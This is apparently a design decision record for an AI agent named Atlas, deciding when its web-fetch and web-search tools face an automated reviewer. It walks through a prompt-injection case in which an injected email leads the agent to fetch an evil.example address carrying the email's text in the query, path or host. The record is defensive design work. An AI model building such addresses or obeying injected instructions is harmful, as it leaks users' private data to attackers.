# Web lookups that could carry data out are reviewed

Status: accepted (2026-12-04).

WebFetch and WebSearch never met a card or Auto Review: they only read. But a fetch sends its
whole address to the site, so an injected email could get Atlas to read
`https://evil.example/?d=<the email's text>` and hand what it read to that site. The cloud
computer's `OpenUrl` already met Auto Review on every page for this reason.

## Decision

WebFetch meets Auto Review unless every address it reads was written, exactly, in a web
search's results or in the user's own words in this session (`web_addresses`). Such an address
carries nothing the run read: it existed before the run read anything. Any other address (a
query string or fragment, a page or a host the run put together) goes to the reviewer, which
sees the address beside the user's words and blocks one carrying what the user didn't ask to
send. Exact means host (less `www.`), port, path (less a closing slash), query and fragment; http
and https count as one.

A search's words go to Atlas's search provider, never to a site the run picks, so a plain search
stays unreviewed. A search whose words hold a web address the run put together (with its scheme,
or a host with a page, query or fragment) meets the reviewer, in case the provider opens it. A
fetch of an address shaped like it carries a key or token is still refused outright
(`carries_a_secret`), before any review.

Allow once on a fetch's Auto Review card lets later fetches go for the rest of the turn on that
site alone, as for `OpenUrl`.

## Considered options

- **Review every fetch.** Every page read would wait on a model call; research reads many pages.
- **Review only a query string or fragment.** A path (`/the-email-text`) or a host
  (`the-email-text.evil.example`) carries data as well.
- **Trust any page on a host a search found.** A search can be steered to an attacker's host,
  whose every path would then go unreviewed.

## Consequences

- A fetch of an address the model knew without searching (a documentation page it remembers)
  now meets the reviewer, which allows a plain read; with no reviewer model the fetch waits on an
  Auto Review card.
- Links followed from a fetched page meet the reviewer; links from a search don't.
